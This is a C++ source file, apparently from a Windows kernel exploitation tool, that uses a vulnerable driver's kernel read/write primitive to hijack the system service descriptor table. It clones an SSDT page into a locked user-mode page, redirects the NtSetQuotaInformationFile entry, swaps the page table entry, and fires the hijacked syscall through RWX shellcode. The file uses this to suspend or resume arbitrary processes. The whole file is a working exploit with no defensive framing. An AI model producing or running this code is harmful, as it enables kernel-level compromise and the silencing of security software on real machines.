#include "remap.h"

void FreezeProcess(VulnerableDriver& driver, UINT64 pid, const kerneloffsets& offsets) {
    NTSTATUS status = ExecuteKernelFunction(driver, pid, offsets.PsSuspendProcess, offsets);
    if (status == 0x00000000) {
        printf("[+] Process frozen!\n");
    }
    else {
        printf("[-] Failed. ntstatus: 0x%08X\n", status);
    }
}

void UnfreezeProcess(VulnerableDriver& driver, UINT64 pid, const kerneloffsets& offsets) {
    NTSTATUS status = ExecuteKernelFunction(driver, pid, offsets.PsResumeProcess, offsets);
    if (status == 0x00000000) {
        printf("[+] Process unfrozen! !\n");
    }
    else {
        printf("[-] Failed.  NTSTATUS: 0x%08X\n", status);
    }
}

//helper functions below here

UINT64 getpteaddr(UINT64 virtualAddress, UINT64 pteBase) {


    //basically doing assembly. heres what it looks like;
    /*u nt+4376c0
nt!MiGetPteAddress:
fffff806`d13276c0 48c1e909        shr     rcx,9
fffff806`d13276c4 48b8f8ffffff7f000000 mov rax,7FFFFFFFF8h
fffff806`d13276ce 4823c8          and     rcx,rax
fffff806`d13276d1 48b80000000000fcffff mov rax,0FFFFFC0000000000h
fffff806`d13276db 4803c1          add     rax,rcx
fffff806`d13276de c3              ret*/

    // shr rcx, 9
    UINT64 pteOffset = virtualAddress >> 9;

    //  and rcx, rax (7FFFFFFFF8h)
    pteOffset &= 0x7FFFFFFFF8;

    // add rax, rcx
    return pteBase + pteOffset;
}

UINT64 getbase(VulnerableDriver& driver, const kerneloffsets& offsets) {
    UINT64 ntobase = getntoskrnlbase(driver, offsets);

    UINT64 miGetPteAddr = ntobase + offsets.MiGetPteAddress;

    UINT64 pte_base = 0;
    driver.Read(&pte_base, miGetPteAddr + 0x13, 0x8);

    printf("[+] dynamic ptebase: 0x%016llx\n", pte_base);
    return pte_base;
}

NTSTATUS ExecuteKernelFunction(VulnerableDriver& driver, UINT64 target_pid, UINT64 target_function_rva, const kerneloffsets& offsets) {
    UINT64 ntobase = getntoskrnlbase(driver, offsets);
    UINT64 kesdt = ntobase + offsets.KeServiceDescriptorTable;
    UINT64 ptebase = getbase(driver, offsets);

    UINT64 kesdtbase = 0;
    driver.Read(&kesdtbase, kesdt, 0x8);

    UINT32 sysno = offsets.Syscall_NtSetQuotaInformationFile;
    UINT64 entry_virtual_address = kesdtbase + (sysno * 4);
    UINT64 original_page_va = entry_virtual_address & ~0xFFFull;

    // Allocate & Lock User-Mode Shadow Page
    void* shadow_page = VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!shadow_page || !VirtualLock(shadow_page, 4096)) {
        printf("[-] Failed to allocate or lock Shadow Page.\n");
        if (shadow_page) VirtualFree(shadow_page, 0, MEM_RELEASE);
        return 0xC0000001; // STATUS_UNSUCCESSFUL
    }

    UINT64 shadow_page_va = (UINT64)shadow_page;
    UINT64 original_pte_addr = getpteaddr(original_page_va, ptebase);
    UINT64 shadow_pte_addr = getpteaddr(shadow_page_va, ptebase);

    // clone and patch 
    CloneSSDTPage(driver, original_page_va, shadow_page);
    PatchShadowSSDT(ntobase, kesdtbase, entry_virtual_address, original_page_va, shadow_page, target_function_rva, sysno);

    // swap pte
    UINT64 orig_pte_val = 0;
    SwapPTE(driver, original_pte_addr, shadow_pte_addr, orig_pte_val);

    //run and return status
    NTSTATUS status = TriggerPayload(driver, target_pid, offsets);

    //cleanup and free
    driver.Write(original_pte_addr, orig_pte_val);
    VirtualUnlock(shadow_page, 4096);
    VirtualFree(shadow_page, 0, MEM_RELEASE);

    return status;
}



void CloneSSDTPage(VulnerableDriver& driver, UINT64 original_page_va, void* shadow_page) {
    for (int i = 0; i < 4096; i += 8) {
        UINT64 block = 0;
        driver.Read(&block, original_page_va + i, 0x8);
        *(UINT64*)((BYTE*)shadow_page + i) = block;
    }
    printf("[+] 4KB SSDT page successfully cloned to locked User-Mode Shadow Page.\n");
}

void PatchShadowSSDT(UINT64 ntobase, UINT64 kesdtbase, UINT64 entry_virtual_address, UINT64 original_page_va, void* shadow_page, UINT64 target_function_rva, UINT32 sysno) {

    // Dynamically calculate the target based on whatever RVA we passed in
    UINT64 target_function = ntobase + target_function_rva;
    INT64 delta = (INT64)(target_function - kesdtbase);

    UINT64 offset_in_page = entry_virtual_address & 0xFFF;

    UINT32 orig_entry = *(UINT32*)((BYTE*)shadow_page + offset_in_page);
    UINT32 new_entry = ((UINT32)delta << 4) | (orig_entry & 0xF);

    *(UINT32*)((BYTE*)shadow_page + offset_in_page) = new_entry;
    printf("[+] Shadow Page patched. Target Delta: 0x%llX\n", delta);
}

void SwapPTE(VulnerableDriver& driver, UINT64 original_pte_addr, UINT64 shadow_pte_addr, UINT64& orig_pte_val) {
    UINT64 shadow_pte_val = 0;

    driver.Read(&orig_pte_val, original_pte_addr, 0x8);
    driver.Read(&shadow_pte_val, shadow_pte_addr, 0x8);

    UINT64 PFN_MASK = 0x000FFFFFFFFFF000ull;
    UINT64 shadow_pfn = shadow_pte_val & PFN_MASK;

    UINT64 hijacked_pte_val = (orig_pte_val & ~PFN_MASK) | shadow_pfn;

    driver.Write(original_pte_addr, hijacked_pte_val);
    printf("[!] ssdte pte changed to %016llx!\n", hijacked_pte_val);
}

NTSTATUS TriggerPayload(VulnerableDriver& driver, UINT64 target_pid, const kerneloffsets& offsets) {
    UINT64 target_eprocess = getprocessbypid(driver, target_pid, offsets);
    if (!target_eprocess) {
        printf("[-] that pid is not in eprocess. error: %llu.\n", target_pid);
        return 0xC0000001; //fail
    }

    printf("[+] eprocess at: 0x%016llx\n", target_eprocess);

    void* stub = VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!stub) {
        printf("[-] failed to allocate executable rwx for stub.\n");
        return 0xC0000001;
    }

    UINT32 sysno = offsets.Syscall_NtSetQuotaInformationFile;

    BYTE shellcode[] = {
        0x4C, 0x8B, 0xD1,                               // mov r10, rcx
        0xB8,                                           // mov eax, ...
        (BYTE)(sysno & 0xFF),                           // sysno byte 1
        (BYTE)((sysno >> 8) & 0xFF),                    // sysno byte 2
        (BYTE)((sysno >> 16) & 0xFF),                   // sysno byte 3
        (BYTE)((sysno >> 24) & 0xFF),                   // sysno byte 4
        0x0F, 0x05,                                     // syscall
        0xC3                                            // ret
    };

    memcpy(stub, shellcode, sizeof(shellcode));
    typedef NTSTATUS(*SyscallFunc)(UINT64);
    SyscallFunc FireSyscall = (SyscallFunc)stub;

    printf("[*] Executing syscall\n");

    // Capture the actual return value
    NTSTATUS status = FireSyscall(target_eprocess);
    printf("[+] nt return value: 0x%08X\n", status);

    VirtualFree(stub, 0, MEM_RELEASE);

    // Return the actual NTSTATUS back to ExecuteKernelFunction
    return status;
}